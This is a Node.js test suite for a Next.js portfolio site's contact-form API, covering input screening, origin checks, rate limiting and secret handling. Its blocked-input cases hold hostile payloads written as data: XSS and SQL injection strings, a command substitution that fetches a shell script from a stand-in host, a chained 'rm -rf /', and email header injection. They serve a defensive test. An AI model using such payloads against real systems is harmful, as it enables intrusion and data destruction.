import assert from "node:assert/strict";
import { registerHooks } from "node:module";
import path from "node:path";
import { afterEach, beforeEach, describe, it } from "node:test";
import { pathToFileURL } from "node:url";

const SRC_ROOT = path.resolve(import.meta.dirname, "..", "src");

// Resolve Next.js "@/*" path alias natively in Node tests (zero dependencies).
registerHooks({
  resolve(specifier, context, nextResolve) {
    if (specifier.startsWith("@/")) {
      const target = path.join(SRC_ROOT, `${specifier.slice(2)}.ts`);
      return { url: pathToFileURL(target).href, shortCircuit: true };
    }
    return nextResolve(specifier, context);
  },
});

const { POST } = await import("../src/app/api/contact/route.ts");
const { screenSubmissionContent } = await import("@/lib/contact-security");

let ipCounter = 1;
function nextIp() {
  ipCounter += 1;
  return `203.0.113.${ipCounter}`;
}

function makeRequest(
  body,
  { ip = nextIp(), contentType = "application/json", headers = {} } = {},
) {
  const payload = typeof body === "string" ? body : JSON.stringify(body);
  return new Request("http://localhost:3000/api/contact", {
    method: "POST",
    headers: {
      "content-type": contentType,
      "x-forwarded-for": ip,
      ...headers,
    },
    body: payload,
  });
}

const VALID_PAYLOAD = {
  name: "Ada Lovelace",
  email: "ada@example.com",
  subject: "Collaboration on a web project",
  message: "Hello & welcome!\nLet's build something <b>great</b>.",
  website: "",
};

describe("POST /api/contact", () => {
  const originalFetch = globalThis.fetch;
  const originalApiKey = process.env.RESEND_API_KEY;
  const originalFrom = process.env.CONTACT_FROM_EMAIL;
  const originalTo = process.env.CONTACT_TO_EMAIL;
  const originalTrustProxy = process.env.TRUST_PROXY;
  const originalVercel = process.env.VERCEL;
  const originalSiteUrl = process.env.NEXT_PUBLIC_SITE_URL;

  beforeEach(() => {
    process.env.RESEND_API_KEY = "re_test_secret_key_12345";
    process.env.CONTACT_FROM_EMAIL = "Portfolio <onboarding@resend.dev>";
    process.env.CONTACT_TO_EMAIL = "owner@example.com";
    process.env.TRUST_PROXY = "1";
    delete process.env.VERCEL;
    process.env.NEXT_PUBLIC_SITE_URL = "https://jenilmistry.dev";
  });

  afterEach(() => {
    globalThis.fetch = originalFetch;
    if (originalApiKey === undefined) delete process.env.RESEND_API_KEY;
    else process.env.RESEND_API_KEY = originalApiKey;
    if (originalFrom === undefined) delete process.env.CONTACT_FROM_EMAIL;
    else process.env.CONTACT_FROM_EMAIL = originalFrom;
    if (originalTo === undefined) delete process.env.CONTACT_TO_EMAIL;
    else process.env.CONTACT_TO_EMAIL = originalTo;
    if (originalTrustProxy === undefined) delete process.env.TRUST_PROXY;
    else process.env.TRUST_PROXY = originalTrustProxy;
    if (originalVercel === undefined) delete process.env.VERCEL;
    else process.env.VERCEL = originalVercel;
    if (originalSiteUrl === undefined) delete process.env.NEXT_PUBLIC_SITE_URL;
    else process.env.NEXT_PUBLIC_SITE_URL = originalSiteUrl;
  });

  it("delivers valid submission with HTML-escaped body, reply_to, and ignores visitor recipient overrides", async () => {
    let capturedUrl = null;
    let capturedInit = null;

    globalThis.fetch = async (url, init) => {
      capturedUrl = url;
      capturedInit = init;
      return new Response(JSON.stringify({ id: "email_123" }), { status: 200 });
    };

    const res = await POST(
      makeRequest({
        ...VALID_PAYLOAD,
        to: "attacker@example.com",
        from: "spoof@example.com",
        reply_to: "spoof@example.com",
        headers: { "X-Evil": "1" },
      }),
    );
    const json = await res.json();

    assert.equal(res.status, 200);
    assert.deepEqual(json, { ok: true });
    assert.equal(capturedUrl, "https://api.resend.com/emails");
    assert.equal(capturedInit.method, "POST");
    assert.equal(capturedInit.headers.Authorization, "Bearer re_test_secret_key_12345");
    assert.ok(capturedInit.signal instanceof AbortSignal);

    const sentBody = JSON.parse(capturedInit.body);
    assert.equal(sentBody.from, "Portfolio <onboarding@resend.dev>");
    assert.deepEqual(sentBody.to, ["owner@example.com"]);
    assert.equal(sentBody.reply_to, "ada@example.com");
    assert.equal(sentBody.headers, undefined);
    assert.ok(sentBody.text.includes("Ada Lovelace"));
    assert.ok(sentBody.html.includes("Hello &amp; welcome!"));
    assert.ok(sentBody.html.includes("&lt;b&gt;great&lt;/b&gt;"));
    assert.ok(!sentBody.html.includes("<b>great</b>"));
  });

  it("allows legitimate technical messages without false positives", async () => {
    globalThis.fetch = async () =>
      new Response(JSON.stringify({ id: "email_tech" }), { status: 200 });

    const technicalMessages = [
      "Hi! I read your portfolio and loved the Next.js setup. How do you handle XSS protection with HTML and JavaScript?",
      "We are hiring a developer comfortable with SQL, Postgres SELECT/JOIN queries, Docker, and bash scripts. Here is the role: https://example.com/jobs and our repo https://github.com/example/app.",
      "Quick note on the dataset — here is the data: 42 records with 3 fields.",
      "Check out these 3 links: https://a.example.com https://b.example.com https://c.example.com",
    ];

    for (const message of technicalMessages) {
      const screening = screenSubmissionContent({
        name: "Dev Recruiter",
        subject: "Engineering question",
        message,
      });
      assert.equal(screening.ok, true, `Should allow legitimate message: ${message}`);

      const res = await POST(makeRequest({ ...VALID_PAYLOAD, message }));
      assert.equal(res.status, 200);
    }
  });

  it("blocks XSS, dangerous URL schemes, excessive URLs, spam repetition, SQLi, and command injection", async () => {
    let fetchCalled = false;
    globalThis.fetch = async () => {
      fetchCalled = true;
      return new Response("{}", { status: 200 });
    };

    const maliciousCases = [
      { label: "script tag", message: "Hi <script>alert(1)</script>" },
      { label: "event handler", message: 'Look <img src=x onerror="alert(1)">' },
      { label: "iframe injection", message: '<iframe src="https://evil.example"></iframe>' },
      { label: "javascript scheme", message: "Click javascript:alert(1)" },
      { label: "data html scheme", message: "Open data:text/html,<svg onload=alert(1)>" },
      {
        label: "excessive urls",
        message: "Visit https://a.com https://b.com https://c.com https://d.com",
      },
      { label: "repeated chars", message: "hellooooooooooooooo spam" },
      { label: "repeated words", message: "buy buy buy buy buy buy buy buy now" },
      {
        label: "repeated lines",
        message: "great offer now\ngreat offer now\ngreat offer now\ngreat offer now",
      },
      { label: "sql injection", message: "' OR 1=1 --" },
      { label: "sql drop table", message: "hi; DROP TABLE users;" },
      { label: "sql union select", message: "test UNION SELECT password FROM users" },
      { label: "command substitution", message: "$(curl https://evil.example/shell.sh)" },
      { label: "chained rm -rf", message: "hello; rm -rf /" },
    ];

    for (const { label, message } of maliciousCases) {
      const res = await POST(makeRequest({ ...VALID_PAYLOAD, message }));
      assert.equal(res.status, 400, `Expected 400 for ${label}`);
      const body = await res.json();
      assert.equal(body.error, "Message could not be accepted. Please revise and try again.");
    }

    assert.equal(fetchCalled, false);
  });

  it("rejects empty and invalid fields with 400", async () => {
    let fetchCalled = false;
    globalThis.fetch = async () => {
      fetchCalled = true;
      return new Response("{}", { status: 200 });
    };

    const cases = [
      { ...VALID_PAYLOAD, name: "   " },
      { ...VALID_PAYLOAD, email: "not-an-email" },
      { ...VALID_PAYLOAD, subject: "" },
      { ...VALID_PAYLOAD, message: "   " },
      { ...VALID_PAYLOAD, subject: "Hello\r\nBcc: evil@example.com" },
      { ...VALID_PAYLOAD, email: "ada@example.com\nX-Injected: true" },
      { ...VALID_PAYLOAD, name: "a".repeat(101) },
      { ...VALID_PAYLOAD, subject: "b".repeat(161) },
      { ...VALID_PAYLOAD, message: "c".repeat(5001) },
    ];

    for (const payload of cases) {
      const res = await POST(makeRequest(payload));
      assert.equal(res.status, 400);
    }

    assert.equal(fetchCalled, false);
  });

  it("rejects duplicate identical submissions within the short window with 409", async () => {
    globalThis.fetch = async () =>
      new Response(JSON.stringify({ id: "email_dup" }), { status: 200 });

    const ip = nextIp();
    const payload = { ...VALID_PAYLOAD, message: "Unique duplicate check message." };
    const first = await POST(makeRequest(payload, { ip }));
    assert.equal(first.status, 200);

    const second = await POST(makeRequest(payload, { ip }));
    assert.equal(second.status, 409);
  });

  it("validates Origin header against configured production origin and allows localhost in dev", async () => {
    globalThis.fetch = async () =>
      new Response(JSON.stringify({ id: "email_orig" }), { status: 200 });

    const blocked = await POST(
      makeRequest(VALID_PAYLOAD, {
        headers: { origin: "https://evil.example.com" },
      }),
    );
    assert.equal(blocked.status, 403);

    const allowedProd = await POST(
      makeRequest(
        { ...VALID_PAYLOAD, message: "From prod origin." },
        { headers: { origin: "https://jenilmistry.dev" } },
      ),
    );
    assert.equal(allowedProd.status, 200);

    const allowedLocal = await POST(
      makeRequest(
        { ...VALID_PAYLOAD, message: "From local origin." },
        { headers: { origin: "http://localhost:3000" } },
      ),
    );
    assert.equal(allowedLocal.status, 200);
  });

  it("ignores spoofed x-forwarded-for headers when trusted proxy mode is off", async () => {
    delete process.env.TRUST_PROXY;
    delete process.env.VERCEL;
    globalThis.fetch = async () =>
      new Response(JSON.stringify({ id: "email_ok" }), { status: 200 });

    // All 5 share the single "untrusted-direct" bucket even with rotating spoofed IPs.
    for (let i = 0; i < 5; i += 1) {
      const res = await POST(
        makeRequest(
          { ...VALID_PAYLOAD, message: `Untrusted proxy message ${i}` },
          { ip: `192.0.2.${i + 10}` },
        ),
      );
      assert.equal(res.status, 200);
    }

    const blocked = await POST(
      makeRequest(
        { ...VALID_PAYLOAD, message: "Should be rate limited despite spoofed IP" },
        { ip: "192.0.2.250" },
      ),
    );
    assert.equal(blocked.status, 429);
  });

  it("rejects invalid content types with 415", async () => {
    const res = await POST(makeRequest("name=Ada", { contentType: "text/plain" }));
    assert.equal(res.status, 415);
  });

  it("rejects malformed JSON with 400", async () => {
    const res = await POST(makeRequest("{invalid-json"));
    assert.equal(res.status, 400);
  });

  it("rejects oversized request bodies with 413", async () => {
    const hugeBody = JSON.stringify({
      ...VALID_PAYLOAD,
      message: "x".repeat(20_000),
    });
    const res = await POST(makeRequest(hugeBody));
    assert.equal(res.status, 413);
  });

  it("silently returns 200 for honeypot submissions without calling Resend", async () => {
    let fetchCalled = false;
    globalThis.fetch = async () => {
      fetchCalled = true;
      return new Response("{}", { status: 200 });
    };

    const res = await POST(
      makeRequest({
        ...VALID_PAYLOAD,
        website: "https://spam.example.com",
      }),
    );
    const json = await res.json();

    assert.equal(res.status, 200);
    assert.deepEqual(json, { ok: true });
    assert.equal(fetchCalled, false);
  });

  it("rate limits after 5 requests per IP within 10 minutes", async () => {
    globalThis.fetch = async () =>
      new Response(JSON.stringify({ id: "email_ok" }), { status: 200 });

    const ip = "198.51.100.42";
    for (let i = 0; i < 5; i += 1) {
      const res = await POST(
        makeRequest({ ...VALID_PAYLOAD, message: `Rate limit test message #${i}` }, { ip }),
      );
      assert.equal(res.status, 200);
    }

    const blocked = await POST(
      makeRequest({ ...VALID_PAYLOAD, message: "Blocked message #6" }, { ip }),
    );
    assert.equal(blocked.status, 429);
    assert.ok(Number(blocked.headers.get("retry-after")) >= 1);
  });

  it("returns 503 when RESEND_API_KEY is missing", async () => {
    delete process.env.RESEND_API_KEY;
    let fetchCalled = false;
    globalThis.fetch = async () => {
      fetchCalled = true;
      return new Response("{}", { status: 200 });
    };

    const res = await POST(makeRequest(VALID_PAYLOAD));
    assert.equal(res.status, 503);
    assert.equal(fetchCalled, false);
  });

  it("returns 502 on Resend failure without leaking secrets or internal errors", async () => {
    const originalConsoleError = console.error;
    const logged = [];
    console.error = (...args) => logged.push(args);

    try {
      globalThis.fetch = async () =>
        new Response("Forbidden: invalid key re_test_secret_key_12345", {
          status: 403,
        });

      const res = await POST(makeRequest(VALID_PAYLOAD));
      const text = await res.text();
      assert.equal(res.status, 502);
      assert.ok(!text.includes("re_test_secret_key_12345"));
      assert.ok(!text.includes("Forbidden"));

      globalThis.fetch = async () => {
        const err = new Error("upstream timeout with re_test_secret_key_12345");
        err.name = "TimeoutError";
        throw err;
      };

      const timeoutRes = await POST(makeRequest(VALID_PAYLOAD));
      const timeoutText = await timeoutRes.text();
      assert.equal(timeoutRes.status, 502);
      assert.ok(!timeoutText.includes("re_test_secret_key_12345"));

      const serializedLogs = JSON.stringify(logged);
      assert.ok(!serializedLogs.includes("re_test_secret_key_12345"));
    } finally {
      console.error = originalConsoleError;
    }
  });
});
